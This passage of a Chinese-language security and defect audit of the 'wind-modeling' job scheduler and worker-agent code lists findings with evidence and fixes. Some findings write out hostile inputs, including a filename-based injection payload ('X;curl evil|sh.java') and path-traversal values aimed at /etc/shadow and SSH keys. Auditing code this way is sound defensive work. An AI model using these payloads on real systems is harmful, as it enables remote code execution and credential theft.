# wind-modeling 代码缺陷审查报告

- **日期**：2026-12-08
- **对象**：master @ `04c507b`（工作树干净，审查当前代码库本身）
- **范围**：`src/wind_modeling/` 全部 Python 模块（调度/核心/数据库/执行后端/引擎/worker_agent/services/api_app/配置）+ `static/js` 前端 + `scripts/` + `tests/`
- **方法**：6 个模块并行只读审查 + 主审逐条对照源码核实（所有行号均已实证）+ 测试套件隔离实验。子代理报告中的两处误判（「sanitize 已剥离绝对路径/盘符」「class_parser 无注入链」）已被主审实证推翻，以本报告为准。
- **结果**：共 **61 项**（Critical 4 / High 20 / Medium 23 / Low 14，含工程与测试问题 4 项）。
- **环境说明**：审查中向 `.venv` 补装了 `pytest`、`httpx`（pyproject 已声明的 dev 依赖），未修改任何源码。

---

## 一、测试套件结论（先读这个）

全量 `pytest`：**20 失败 / 219 通过**。隔离实验定位：

| 实验 | 结果 |
|---|---|
| A. 单跑 `tests/test_agent_import_boundary.py` | 8/8 全过（runtime 本身干净） |
| B. 去掉边界测试后跑 test_db / test_execution / test_runner_contract / test_local_toolkit | 39/39 全过 |
| C. 单跑 test_retention + test_platform_prepare | 仍 6 失败（真实过时测试） |

**结论**：20 个失败 = **14 个测试污染假失败**（见 H-20）+ **6 个过时测试**（见 M-23、L-13）。产品代码没有直接被这 20 个失败判死刑，但测试基建缺陷让 CI 全红、掩盖真实回归，必须修。

---

## 二、Critical（4 项）

### C-1 路径清洗放行根段/盘符 + blob 收发无 containment → 任意文件读/写
- **位置**：`src/wind_modeling/services/uploads.py:49-64`（根因）；`worker_agent/gateway.py:438、476`；`worker_agent/runtime.py:314`
- **证据**：`sanitize_rel_path` 的过滤集 `_UNSAFE_SEGMENTS={"..",".",""}` 不含 `"/"`，`segment in (":",)` 只匹配裸冒号、匹配不到 `"C:"`。实测：`'/etc/passwd'→'//etc/passwd'`；`'C:\fakepath\Foo.java'→'C:/fakepath/Foo.java'`（docstring 声称剥成 `Foo.java`，实际未剥）。pathlib 拼接遇绝对路径整体重置：`job_upload_dir(job_id) / '//etc/passwd' → '//etc/passwd'`。
- **分析**：浏览器上传路径有 `resolve()+startswith` 兜底（uploads.py:106-108），但 **Agent 协议三个文件通道都没有兜底**：
  1. `gateway._on_blob_get`（:438）：已配对 Agent 持任务期间发 `blob.get rel_path='//etc/shadow'`（Linux Hub）或 `'C:/Users/.../id_rsa'`（Windows Hub），Hub 只查 `is_file` 就把任意文件流式回传；
  2. `gateway._on_blob_begin`（:476）：Agent 回传「结果」可写到 Hub 任意路径（如启动目录 → RCE）；
  3. `runtime._on_blob_begin`（:314）：恶意 Hub 或 ws:// 明文 MITM 可向 Agent 机任意路径写文件。
  任何能拿到注册码配对的用户（注册码还会经 H-12 泄漏）即可攻击 Hub。
- **修复**：清洗时显式丢弃根段 `/`、`//` 与 `^[A-Za-z]:` 盘符段；所有拼接后校验 `target.resolve().is_relative_to(root.resolve())`，不满足即拒绝。

### C-2 文件名→类名回退→未引号 `rm -f` → Linux 建模机命令注入（游客可触发）
- **位置**：`src/wind_modeling/engine/platform.py:189、203`；`services/class_parser.py:50`；`engine/steps.py:473-480、117、508`
- **证据**：
  - `class_parser.py:50`：`class_name = match.group(1) if match else path.stem` —— 无 `public` 声明时 FQCN 回退到**文件名主干**，无标识符白名单校验（`extract_model_classes` 只要求有 package + 任意 class 声明，:93-106）。
  - `sanitize_rel_path` 保留 `;`、`|`、`$`、空格等 shell 元字符。
  - `steps.py:473-480` `prepare_file_rel_paths` 把类名填进 `src/{package_path}/{class_name}.java` 等 13 个模板；`platform.py:189` Linux 分支 `rm -f {wt_home}/{rel}` **无引号**（对比 :175 `rm -rf` 有引号），:203 `mkdir -p` 同样无引号；经 `executor.execute_commands` 在交互 bash 执行。
- **分析**：上传名为 `X;curl evil|sh.java`、内容为 `package ext.app; class Foo {}` 的文件 → FQCN=`ext.app.X;curl evil|sh` → prepare/cleanup 阶段在 Linux 建模机执行 `rm -f /wt/src/ext/app/X;curl evil|sh.java` → **以 SSH 账号权限（常为 root）执行任意命令**。Windows Hub 上 `|` 非法文件名，但 `;` 合法，`X;reboot;.java` 类载荷同样可行。本机 Linux 工具包路径有 `re.fullmatch(r"[\w$]+", src.stem)` 校验（linux_toolkit.py:26）不受影响；SSH 路径完全暴露。
- **修复**：Linux 分支用 `shlex.quote` 包裹完整路径；`class_parser` 对回退的 `path.stem` 做 Java 标识符白名单校验（不合法直接拒绝上传/建模）。

### C-3 执行超时只判 FAILED + 释放节点，从不 cancel 执行端 → 同机并发
- **位置**：`src/wind_modeling/scheduler/scheduler.py:254-279`（`_enforce_timeouts`）；`execution/ssh_backend.py:45-55`
- **证据**：`_enforce_timeouts` 对超时 RUNNING 任务 `detach_job` + `transition(FAILED)`，全函数无 `backend.cancel`；SSH 后端是每任务一个 daemon 线程，`cancel()`（:57-61）存在但无人调用。
- **分析**：超时后远端 Windchill 流水线继续跑，节点却被释放，下一 tick 即派新任务 → **同一台 Windchill 上两条建模流水线并发**（Windchill 不支持并发），产物互相覆盖/损坏。与 C-4、H-14、H-19 同属「释放/重排前不确认执行端已停」缺陷族。
- **修复**：超时先 `backend.cancel(job_id)` 并确认执行端退出（或至少置取消标记 + 延迟释放）再 detach；`is_running` 为真时不得释放节点。

### C-4 迟到回调无条件 detach + detach 不校验占用归属 → 清掉新任务占用、同机并发
- **位置**：`src/wind_modeling/scheduler/scheduler.py:487-489（on_finished）、535-536（on_lost）`；`db/repositories/workers.py:223-228`
- **证据**：`on_finished` 先 `detach_job(row.worker_id)` 再做条件 transition；`detach_job` 的 WHERE 只有 worker id，**不校验 `current_job_id == job_id`**；超时/失联路径不清 `jobs.worker_id` 列。
- **分析**：任务 A 超时被判 FAILED（worker_id 仍=W）→ W 接了任务 B → A 的 SSH 线程迟到完成回调 `on_finished(A)`：transition rowcount=0 静默失败，但 **detach 已把 B 的占用清掉** → 第三个任务 C 派入同机并发，B 成幽灵 running。`on_lost` 同模式。
- **修复**：`detach_job` 加 `current_job_id == job_id` 条件；且仅在 transition 成功后 detach；终态/重排时清 `jobs.worker_id`。

---

## 三、High（20 项）

### H-1 派发-取消竞态 → 节点永久假忙，该机队列停摆（仅重启可解）
- **位置**：`scheduler/scheduler.py:350-364（_start_job）、296-313`；`db/repositories/jobs.py:341-353、303-311`
- **证据**：`_dispatch` 先在独立 read_session 读队列快照，再 `_start_job`：`attach_job` 成功（节点置 BUSY+current_job_id）→ `increment_attempt` → `transition(QUEUED→DISPATCHING)`。`request_cancel` 允许 `queued→canceled` 直接跃迁；若取消落在读快照与写事务之间，transition rowcount=0 **返回 False 不抛异常**，`write_session` 正常提交。
- **分析**：节点被一个已取消任务永久占住。无自愈：心跳不清 `current_job_id`（workers.py:256-258）、巡检只扫 DISPATCHING/RUNNING/LOST（scheduler.py:165）、`free_candidates` 要求占用为空（workers.py:193）、yaml 同步不重置既有行、Agent 重连也不清。只有重启 `recover_on_startup`（worker_registry.py:282-284）释放。附带 `increment_attempt` 白耗重试预算。
- **修复**：transition 失败时**同一事务内** detach 回滚（或先 transition 成功再 attach）。

### H-2 Agent 重连顶替不继承任务 → 运行中任务结果丢失 + 重复执行循环
- **位置**：`worker_agent/gateway.py:219-228、72、515-516、529-530`；`worker_agent/runtime.py:180-183、267-273、410-431`
- **证据**：顶替旧会话时新建 `AgentSession`（current_job_id 默认 None），注释声称「不丢正在跑的任务」但无接管逻辑；`_teardown` 见 `replaced_by` 直接 return 不上报 lost。Agent 侧 `_session` 结束清 `current_job=None` 但旧 `_job_task` 持死 socket 继续跑，结果发送异常被 suppress 吞掉；新派发因 `_job_task` 未结束被静默忽略。
- **分析**：执行中网络抖动 ⇒ 首次执行成果全部丢失；Hub `is_running` 为假 → RUNNING 判 lost → 重排队 → 重派同节点 → Agent 忽略 → 60s 宽限再 lost，循环直到旧任务结束再整体重跑。
- **修复**：顶替时把 `previous.current_job_id`（及 pending_blob）继承给新会话；Agent 会话结束时取消/接管 `_job_task` 并缓存结果待重连补发。

### H-3 outbox pump 线程永久泄漏 → 多次重连后 Agent 停摆 + 跨会话吞日志
- **位置**：`worker_agent/runtime.py:243-250、180-182、131`
- **证据**：`item = await asyncio.to_thread(self._outbox.get)` —— `SimpleQueue.get` 无超时阻塞；会话退出仅 `task.cancel()` 不 await。`to_thread` 的取消不会终止已运行线程。
- **分析**：每次断线重连泄漏 1 个线程，占满默认 ThreadPoolExecutor（min(32, cpu+4)）后 `runner.run`/cleanup 的 `to_thread` 全部饿死——**心跳正常但永远不执行任务**。`_outbox` 是实例级共享队列，泄漏线程醒来还会抢走新会话的日志项投递到已取消的 future（日志丢失）。
- **修复**：改 `loop.call_soon_threadsafe` + `asyncio.Queue`，或 get 加超时轮询并在 cancel 后 await 回收。

### H-4 CANCELING 状态无收敛路径 → 永久卡死
- **位置**：`scheduler/scheduler.py:165、262、540`；`core/job.py:118-120`
- **证据**：巡检只扫 DISPATCHING/RUNNING/LOST；超时只扫 RUNNING；`on_lost` from_statuses=[DISPATCHING, RUNNING]，而领域表明确允许 CANCELING→LOST。
- **分析**：取消中执行端失联（agent 断线确会调 on_lost）→ transition 静默失败但节点已 detach → 任务永久卡 CANCELING（ACTIVE 态，占队列视图）。
- **修复**：把 CANCELING 纳入巡检/超时/on_lost 的 from_statuses。

### H-5 cancel_requested 永不消除 → 被取消任务永远无法重试成功
- **位置**：`db/repositories/jobs.py:68、356`；`services/job_service.py:216-231`；`scheduler/scheduler.py:490-504`
- **证据**：全仓库 `cancel_requested` 只有创建置 False 与 request_cancel 置 True 两处写入；transition 到 QUEUED（失联重排/手动重试）从不清除；`on_finished` 以 `canceled=bool(row.cancel_requested)` 裁定终态。
- **分析**：执行中被取消的任务重试后，当 tick 即被再次下发取消 → 秒变 CANCELED，**这类任务永远无法重试成功**。DISPATCHING 期取消后失联重排还会违背取消意图再次执行。
- **修复**：to_status=QUEUED 时重置 `cancel_requested=False`。

### H-6 交互 shell 命令超时被静默当作成功 → 假成功 + shell 失步
- **位置**：`engine/executor.py:141-161、186`；`engine/steps.py:336-339`
- **证据**：`_send_and_wait` 循环到 `end_time` 后直接 `return output`，无超时标志；成败仅凭 `FAIL_MARKERS` 负向匹配，不要求 `BUILD SUCCESSFUL`。默认 timeout=60s，而 ant class/sql_script 通常需数分钟。
- **分析**：60s 超时返回的半截输出不含失败标记 → generate 判成功；下一条命令被敲进仍在跑 ant 的同一 shell，输出归属错乱；最终可能收回旧产物并标 SUCCEEDED。与 M-14（提示符误判）叠加放大。
- **修复**：超时返回显式失败/抛异常；ant 结果以 `BUILD SUCCESSFUL` 正向确认。

### H-7 collect_files 无条件返回 True → 零产物假成功
- **位置**：`engine/steps.py:585-590`
- **证据**：13 个 RESULT_TEMPLATES 全部下载失败也只记 warning，`return True, None`。
- **分析**：生成实际失败/路径错/权限错时任务仍 SUCCEEDED、结果目录为空。对比本机后端 `_validate_dist` 强制要求 ClassInfo.ser/create_*_Table.sql（local_backend.py:75-83），SSH 路径无等价校验。
- **修复**：至少校验关键产物（ClassInfo.ser、create_*_Table.sql）下载成功，否则返回失败。

### H-8 Windows exec 通道超时/异常不关闭 + stdout/stderr 顺序读死锁风险
- **位置**：`engine/executor.py:168-170、218-220`
- **证据**：两处 `exec_command` 后先读尽 stdout 再读 stderr，无 try/finally 关闭 channel；except 只返回 False。
- **分析**：超时后通道不关、远端 ant/windchill 进程可能继续运行（无 tty 的 exec 进程不随通道关闭必然终止）→ 下一任务再启 windchill shell 即并发建模；stderr 量大填满窗口时与 stdout 互相阻塞，只能靠超时解套并落入泄漏。
- **修复**：try/finally 关闭 channel（必要时先 kill 远端进程）；stdout/stderr 并发读取。

### H-9 Linux 本机离线建模丢弃任务编码 → GBK 源码必崩
- **位置**：`execution/linux_toolkit.py:25、37-40、15`；`execution/local_backend.py:234`
- **证据**：`src.read_text(encoding="utf-8-sig")` 硬编码；ant 参数只有 `-Dclass.includes`/`-Dgen.input`，无 `-Dencoding`；env `LANG=C.UTF-8`；local_backend 启动命令未传编码。
- **分析**：平台明确接受 GBK 上传且调度器把 encoding 放进 task.extra（scheduler.py:380-383），SSH 路径据此传 ant `-Dencoding`（steps.py:302-318）；Linux 本机路径（最近提交新增）被判为 GBK 的文件 `read_text` 直接 UnicodeDecodeError。
- **修复**：把 `task.extra["encoding"]` 传给 linux_toolkit，按其读源码并给 ant 加 `-Dencoding`。

### H-10 local 取消只杀直接子进程 → 孤儿 ant 继续写 + 锁已释放 → 并发污染
- **位置**：`execution/local_backend.py:124-135、247-258、209`
- **证据**：cancel 与输出循环均只 `proc.terminate()`；Windows 下仅杀 powershell.exe，不杀其 java/ant 子进程；finally 随即 `_release_lock`。另有竞态：`handle.proc` 在 :247 才赋值，cancel 在 :130 读到 None 即放弃；输出循环只在收到一行后才查 cancel，静默进程无视取消跑到底。
- **分析**：取消后孤儿 ant 继续写 toolkit dist/codebase，锁却已释放，下一任务立即开工 → 两个 ant 并发、产物交叉污染。
- **修复**：Windows 用 `taskkill /T /F`（或 CREATE_NEW_PROCESS_GROUP+CTRL_BREAK），Linux 用 `start_new_session+killpg`；Popen 前后加锁并启动前复查 cancel。

### H-11 匿名 /system/info 明文泄漏数据库 DSN（含账号密码）
- **位置**：`settings.py:194`；`api_app/routes/system.py:33-38`
- **证据**：`public_dict` 注释自称「不含任何凭据」，却原样返回 `self.database_url`；`/info` 路由仅 `Depends(get_ctx)` 无鉴权。
- **分析**：换用外部库（官方示例 `postgresql+psycopg://user:pw@host/...`）后，任何匿名访客 GET 即拿 DB 账号密码；DB 可达时可直读 sessions（会话劫持）、password_hash、workers.auth_key（冒充 Agent）。同时泄漏 data_dir/servers_file 绝对路径。默认 sqlite 无凭据，故 High。
- **修复**：DSN 脱敏（去 userinfo，仅留方言/host/库名）。

### H-12 Agent 注册码明文写入 worker.note，随公开接口泄漏
- **位置**：`worker_agent/gateway.py:311`；`services/mapping.py:62`；`api_app/routes/workers.py:22-27`；`api_app/routes/system.py:119`
- **证据**：配对时 `note=f"注册码 {code} 配对"`；`worker_to_dict` 带出 note；GET /workers 与 /system/stats 的 worker_list 对游客开放。
- **分析**：注册码承诺「明文只在创建响应出现一次」、列表仅管理员可见。max_uses>1 且未过期时，任何匿名人可从 note 读到仍有剩余次数的有效码，配对伪造节点混入调度池（再叠加 C-1 攻击 Hub）。单次码虽已核销也违背承诺。
- **修复**：note 不写码明文（留尾 4 位/哈希），或 note 从公开序列化剔除。

### H-13 管理员「停用」Agent 节点被心跳/自动重连静默撤销
- **位置**：`worker_agent/gateway.py:265-266、353-355`；`db/repositories/workers.py:256-257`；`services/worker_registry.py:237-238`；`api_app/routes/workers.py:45-57`
- **证据**：worker_key 认领分支无条件 `row.enabled=True; row.status="online"`；心跳转发丢弃帧内 job_id 恒走 `status=ONLINE` 分支；registry 的 upsert 同模式；set_enabled(False) 仅改 DB，不断开 WS、不吊销密钥。
- **分析**：停用后 ≤10s 心跳把状态刷回 online（界面误导）；Agent 以 ≤30s 退避无限重连，任何一次网络抖动/重启即完全复活并可接任务。**对失控/被入侵节点，管理员遏制手段彻底失效**，只能删节点。
- **修复**：密钥认领尊重 enabled（停用拒绝握手）；心跳不得把 disabled 节点置 online；停用时同步 `gateway.drop_session`。

### H-14 在线探测回写不复查忙碌 → 刚派单节点被刷 offline → 误判失联重派、同机并发
- **位置**：`services/health.py:88-90、126-138`；`db/repositories/workers.py:230-242`
- **证据**：busy 集合只在快照时收集；`asyncio.gather` 探测期间（2s 超时 TCP 握手）调度器可派单置 BUSY；回写只跳过旧 busy 集合，`set_status` 无条件 UPDATE。
- **分析**：探测恰好失败（sshd MaxStartups 丢新连接、瞬时抖动——已建立 SSH 会话不受影响）→ BUSY 节点被置 OFFLINE → 下一 tick RUNNING 判 lost → 重排队 → 30s 后探测成功又 ONLINE → 同一任务再派同机，而第一个 SSH 线程仍在跑 → 同机并发。docstring「忙碌中的节点不探测」只在快照时刻成立。
- **修复**：回写改条件更新（WHERE current_job_id IS NULL）或写事务内复查忙碌。

### H-15 任务详情页历史日志每次打开必现双份渲染
- **位置**：`static/js/pages/jobDetail.js:340-353、84-95`；`static/js/ws.js:15、24`；`api_app/routes/ws.py:89-90`
- **证据**：REST `api.jobLogs(jobId,0,2000)` 渲染后不回写 `socket.lastSeq`（恒 0）；connect 带 `since_seq=0`，服务端全量 backlog 补发；`appendLine` 无 seq 去重。
- **分析**：每次打开详情页历史日志完整渲染两遍，挤占 MAX_LINES=5000 上限（长任务会把更早的日志顶掉）。
- **修复**：用历史最后一条 seq 初始化 lastSeq，或按 seq 去重。

### H-16 >2000 条日志的任务永久丢失中间段（断线补发承诺失效）
- **位置**：`static/js/pages/jobDetail.js:342`；`execution/logbus.py:131`；`db/repositories/logs.py:65`；`api_app/routes/ws.py:89`
- **证据**：REST 与 backlog 均升序截断前 2000 条；lastSeq 停在 2000；实时流只推新日志；协议无续页动作。
- **分析**：ant 构建日志轻松超 2000 行；2001..N 永不显示且无加载更多入口——与 ws.py:20「日志不丢、不重」承诺矛盾。
- **修复**：backlog 按 since_seq 循环翻页追平后再切实时流。

### H-17 Agent 侧 blob.begin 的 job_id 不校验归属也不清洗 → 工作目录外任意写
- **位置**：`worker_agent/runtime.py:293-316`
- **证据**：`job_id = str(frame.get("job_id") or "")` 未校验等于 `self.current_job`、未清洗；`target = self.config.work_root / job_id / "src" / rel`。对照 Hub 侧 gateway.py:467 有 `_owns` 校验，Agent 侧完全缺失；无任务在跑时也接受。
- **分析**：恶意 Hub 或 ws:// MITM 发 `job_id='../../../../home/user/.ssh'` 即可把后续二进制帧写到任意路径（Linux 同样可穿越）。
- **修复**：blob.begin 必须校验 `job_id == self.current_job` 且匹配 `^[A-Za-z0-9_-]+$`，否则拒收。

### H-18 HMAC 只签 job_id|expires，任务载荷/清理前缀/取消全部未签名
- **位置**：`execution/protocol.py:98-113、124-133`；`worker_agent/gateway.py:147-174`
- **证据**：`payload = f"{job_id}|{expires}"`；下发的 model_classes/files/options(cleanup_prefixes、encoding)/label 均在签名外；`job.cancel` 完全无签名。
- **分析**：协议自称「防止第三方向 Agent 的连接注入假任务」，但默认示例即 ws://；MITM 保留合法 job_id/sig 即可篡改建模类、文件清单、清理前缀 → 在用户 Windchill 上执行任意建模类/删除任意包。签名只认「任务编号」不认「任务内容」。
- **修复**：job.assign/cleanup.assign 全部业务字段规范化 JSON 后纳入 HMAC；job.cancel 同样签名；文档强制 wss。

### H-19 DISPATCHING 宽限重排不查执行端存活、不 cancel，回调无 attempt 代际隔离
- **位置**：`scheduler/scheduler.py:170-173、203-224、449-466`；`execution/ssh_backend.py:39、48、117-119`
- **证据**：DISPATCHING 60s 宽限只凭 updated_at（RUNNING 分支有查 `backend.is_running`，此分支没有）；重排前不 cancel 旧执行；`_running` 按 job_id 直接覆盖旧 token，旧线程 `_forget` 会删掉新 token。
- **分析**：Agent 拒单循环（M-3）或 SSH 线程启动慢时，旧执行未死即重派回同机双执行；旧线程回调会推进/终结新 attempt，`is_running` 被旧线程误清引发连锁 lost/重排。
- **修复**：重排前查 is_running 并 cancel；回调带 attempt 代际校验；`_running` 键加代际。

### H-20 【工程】边界测试 sys.modules purge 污染整个测试会话（14 个假失败）
- **位置**：`tests/test_agent_import_boundary.py:116-126`
- **证据**：删除全部 `wind_modeling.*` 模块但不清 `_FORBIDDEN_TOP`（fastapi/starlette/sqlalchemy 等）。前面测试（test_agent*）预热过 Hub 栈 → 本用例必失败；purge 后后续测试出现「双模块身份」：测试函数内 `import wind_modeling.session` 得到新模块，而 collection 期绑定的 runner/异常类仍指旧模块 → monkeypatch 失效（test_execution/test_runner_contract 真的发起 SSH getaddrinfo）、`pytest.raises(PairingError)` 类身份不匹配（test_db）、monkeypatch 字符串目标打到新模块（test_local_toolkit）。
- **分析**：隔离实验证实（见第一节）：单跑边界测试全过、去掉它后 4 个受害文件 39/39 全过。CI 全红且掩盖真实回归。
- **修复**：该用例改在**子进程**（干净解释器）里跑；或同时 purge/恢复顶层禁运模块并在用例后还原。

---

## 四、Medium（23 项）

### M-1 清理与任务派发无互斥（Agent 侧 + Hub 侧）
- **位置**：`worker_agent/runtime.py:514、557、363、276-279`；`services/cleanup_service.py:93-112`；`worker_agent/gateway.py:568`
- **证据**：Agent 的 cleanup 只在开头查一次 `current_job`，随后长时间 `to_thread` 跑 SSH，期间 job.assign 只查 `current_job`（为 None）即接单；Hub 的 cleanup_online_workers 快照「空闲」后无任何占用标记即 `to_thread` 清理；local 清理也不拿工具包锁。cleanup task 未存引用（GC 风险）。
- **分析**：清理删包与建模上传/生成并发操作同一 Windchill，违反 concurrency=1，任务失败或产物不完整。
- **修复**：统一忙标志/锁覆盖 job 与 cleanup；清理前原子占用节点（cleaning 标记），完成后释放；保存 task 引用。

### M-2 job.assign 在 1h TTL 内可重放重复执行
- **位置**：`execution/protocol.py:52、124-133`；`worker_agent/runtime.py:351-367`
- **证据**：verify_job 只查过期+HMAC；任务结束后 `current_job=None`，无「已执行 job_id」记录；protocol.py:7 宣称「按 job_id 幂等」未实现。
- **分析**：ws:// 下截获合法派发帧，1 小时内（含任务完成后）重放即可让 Agent 再次执行同一建模/清理；Agent 重启后同样无记忆。
- **修复**：本地持久化最近已执行 job_id 集合（或签名加一次性 nonce）。

### M-3 Agent 拒单/忙时静默忽略 + Hub 不处理 ERROR 帧 → 60s 占位循环
- **位置**：`worker_agent/runtime.py:267-269、357-362`；`worker_agent/gateway.py:345-421`
- **证据**：签名无效只回 ERROR 不回 job.result；忙时 `logger.warning; return` 什么都不回；gateway._on_frame 无 MSG.ERROR 分支（落到「不支持的消息类型」）。派发前已置 session.current_job_id。
- **分析**：拒单后 Hub 会话一直 busy，任务卡 DISPATCHING 到 60s 宽限重排（与 H-19 叠加成循环），期间节点不可用，用户看到长时间「执行中」假象。
- **修复**：拒单必须回 `job.result(ok=False, error=原因)`；Hub 处理 ERROR 帧并释放占用。

### M-4 blob.end 不校验任务归属 → 跨任务日志注入
- **位置**：`worker_agent/gateway.py:492-505`
- **证据**：`_on_blob_end` 直接用帧内 job_id 调 on_log，无 `_owns` 检查（对比 blob.begin/log/job.result 均有）。
- **分析**：持任务 A 的 Agent 发 `{"t":"blob.end","job_id":"<他人任务B>"}` 即可把自选 rel_path 文本写进 B 的日志流，B 的所有者实时看到伪造内容。
- **修复**：开头校验 `_owns`，或改用 pending_blob 记录的归属 job_id。

### M-5 注册允许空密码 → 可被任何人登录的账号
- **位置**：`services/auth_service.py:217-218`
- **证据**：`if password is None` 只拒 None；change_password/reset_password 均 `if not new_password` 拒空串，标准不一致。
- **分析**：持邀请码者传 `password=""` 可建号并自动登录；此后任何人用 用户名+空密码 即可登录该账号。
- **修复**：`if not password or not password.strip()` 拒绝，并设最小长度。

### M-6 保留期清理与手动重试竞态 → 删掉刚重排队任务的文件与 DB 行
- **位置**：`services/retention.py:52-65、96-101`
- **证据**：read_session 取终态快照后逐个「删文件→删行」，`_delete_rows` 无条件按 id 删，不复查状态；单轮最多 5000 任务，窗口分钟级。
- **分析**：期间用户对过期失败任务点重试（任意终态可重试）→ 任务变 QUEUED，但清理仍删其上传目录（重试不重新上传）并删 job 行 → 排队任务凭空消失或重跑必失败。`delete_terminal`（job_service.py:128-143）同模式。
- **修复**：写事务内条件删除（WHERE status IN 终态 AND finished_at<阈值），rowcount=0 跳过；删文件前复查状态。

### M-7 删任务「先删文件后删行」且部分失败不回滚 → 不可逆半删除态
- **位置**：`services/job_service.py:139-141`；`services/retention.py:79-94`
- **证据**：`_remove_files` 依次删 upload/result 两目录，第二个失败 return None（第一个已删）；delete_terminal 报错回滚 DB，但文件已不可逆丢失。
- **分析**：Windows 下结果文件被占用（杀毒/索引）时接口报「无法删除」、任务行保留，但上传目录已没了 → 该任务重试必失败。
- **修复**：先条件删 DB 行（或标记 deleting）再删文件；文件删不掉保留任务并标记待清理。

### M-8 Agent 回传产物无大小/数量配额 → 可写满 Hub 磁盘
- **位置**：`worker_agent/gateway.py:476-490`
- **证据**：`_on_binary` 直接 write，全程无累计计数与上限（用户上传有三道配额，回传方向零限制）。
- **分析**：恶意或失控节点持续 blob.begin+二进制帧向 data/results/ 写无限文件，耗尽 Hub 磁盘（数据库/日志同盘）致整平台瘫痪。Agent 自身的 32MB 限制（runtime.py:443）可被绕过。
- **修复**：blob 流加单文件与单任务累计上限（复用 settings 配额），超限断连判失败。

### M-9 邀请码仅 32bit 熵、默认永不过期、登录/注册无限流
- **位置**：`db/repositories/users.py:96`；`services/auth_service.py:180-182、151-163`
- **证据**：`"WM-INV-" + secrets.token_hex(4).upper()`（2^32）；ttl_hours 默认 None → expires_at=None；login/register 无失败计数/延迟/锁定。
- **分析**：公网可无限速撞库管理员密码；任意登录用户可发码，池内多码并存，/register 高速枚举数天可命中后自行注册并继续发码扩散。对比 Agent 注册码 80bit 明显偏弱。
- **修复**：邀请码 ≥128bit（token_urlsafe(16)）+ 默认有效期；login/register 按 IP+账号限速/锁定。

### M-10 uploads containment 用无分隔符字符串前缀 + 盘符未剥（防线脆弱/行为分歧）
- **位置**：`services/uploads.py:106-108、49-64`
- **证据**：`str(target).startswith(str(root.resolve()))` 无路径分隔符边界；sanitize 不剥 `C:` 盘符（docstring 声称剥）。
- **分析**：Windows Hub 上跨盘符绝对路径被前缀检查拦下 → 带 fakepath 的浏览器上传被误拒 400（功能性）；同盘符绝对路径若以 root 字符串开头则放行并可 mkdir 写入——当前定长 ULID 无法精确命中他人目录，但 containment 防线已破（id 方案/目录布局一旦变化即成跨任务覆盖）。与 C-1 同根因。
- **修复**：sanitize 剥盘符/UNC 根段；containment 改 `is_relative_to`/`commonpath`。

### M-11 _assert_legal 的 any 语义放行领域表禁止的跃迁
- **位置**：`db/repositories/jobs.py:313-325`；`core/job.py:106-108`
- **证据**：任一源合法即 return；`on_finished(ok=True)` from=[DISPATCHING, RUNNING] 可实际执行领域表禁止的 DISPATCHING→SUCCEEDED。
- **分析**：状态机红线（ARCHITECTURE §7）失效；实际影响小但破坏「仓储层拦截非法跃迁」的设计承诺。
- **修复**：逐源 all 校验，或拆单源 transition。

### M-12 迁移吞掉一切异常 + 无条件推进版本 → schema 缺列被永久固化
- **位置**：`db/migrations.py:70-75、80-86、92-98、103-126、140-166、171-182、213-217`
- **证据**：所有 ALTER 用 `except Exception: pass`（磁盘满/锁超时/权限都当成「列已存在」），随后 `_set_version` 照常推进；重跑时 version>=target 直接跳过，无法自愈。
- **修复**：先 inspector 检查存在性，只豁免重复对象错误，其余上抛阻止版本推进。

### M-13 SIGTERM/崩溃泄漏整份 windchill 临时工作树（GB 级）
- **位置**：`execution/linux_toolkit.py:11-13`
- **证据**：`TemporaryDirectory` 上下文内 `cp -a` 整份 windchill；local_backend 取消发 SIGTERM（默认处置立即终止），`__exit__` 不执行；bwrap --die-with-parent 只停 ant 不清目录。
- **分析**：每次取消/崩溃在工具包根目录遗留一份完整拷贝，反复取消即磁盘耗尽。
- **修复**：注册 SIGTERM handler 走正常清理，或启动时清扫残留 tmp* 工作树。

### M-14 提示符正则在任意 recv 块边界误判「命令完成」
- **位置**：`engine/platform.py:92`；`engine/executor.py:154`
- **证据**：`(?:wt\>\>|[$#]\s*$|>+\s*$)` 对逐块累积缓冲 search，`$` 匹配当前缓冲末尾；4096 字节任意切块下，ant/javac 输出中恰落块尾的 `>`（泛型签名）、`$`（内部类名）、`#` 都触发提前 break。
- **分析**：输出截断、下一条命令在上一条未完成时发出，shell 失步（与 H-6 叠加）。
- **修复**：要求整行末尾锚定 + 短暂静默确认，或改 exec 通道+退出码。

### M-15 逐块独立解码撕裂多字节字符 → 中文日志周期性乱码
- **位置**：`engine/executor.py:123`；`engine/platform.py:95-100`
- **证据**：每 4096 块先整块 utf-8、失败整块回退 gbk(replace)，无增量解码器。
- **分析**：UTF-8 中文/GBK 双字节跨块边界时，前后两块都解码失败 → 整块按 GBK 乱码，长输出必然周期性出现。
- **修复**：`codecs.getincrementaldecoder` 维护跨块状态，或按平台固定编码流式解码。

### M-16 SFTP 下载器 connect 无 timeout → collect 可长时间阻塞且不可取消
- **位置**：`engine/steps.py:376-381`（对比上传器 :157-162 有 timeout=10）
- **分析**：TCP 可连但不回 banner/认证停滞的主机可阻塞数分钟（timeout=None 走 OS 默认）；取消只在步骤间生效，任务卡 RUNNING、节点 BUSY。
- **修复**：connect 加 timeout 与 banner_timeout/auth_timeout。

### M-17 崩溃残留 .wm-busy.lock 永不清理 → 本机工具包永久「忙碌」
- **位置**：`execution/local_backend.py:267-278`
- **证据**：`open(lock_path,"x")` 排它创建，FileExistsError 即失败；写入的 pid 从未被读取校验。
- **分析**：Hub 被 kill -9/OOM/断电时 finally 不执行，锁残留；此后所有 local 任务 prepare 即失败，需人工删文件。
- **修复**：获取锁时校验锁内 pid 是否存活（或启动时清扫），陈旧锁自动接管。

### M-18 REST loadJob 无条件覆盖更新的 WS 状态 → 终态卡死、下载按钮消失
- **位置**：`static/js/pages/jobDetail.js:289-298、349-352`；`api_app/routes/ws.py:105-108`
- **证据**：connect 后 `await loadJob()` 的 REST 响应可晚于 WS hello/onJob 推送到达并无条件覆盖 state.job；pump_state 仅状态键变化才推；5s 定时器只调 loadQueue/loadResults 不调 loadJob。
- **分析**：终态(succeeded)被回退成 running 后不再有任何推送纠正 → 状态永久卡死、下载按钮消失。
- **修复**：快照加版本/时间戳比较，旧数据不回写。

### M-19 列表页轮询/筛选请求无序号防护 + 全局 ID 渲染 → 乱序覆盖/跨页回写
- **位置**：`static/js/pages/jobs.js:86-105、102、211`；`static/js/pages/workers.js:572-586`
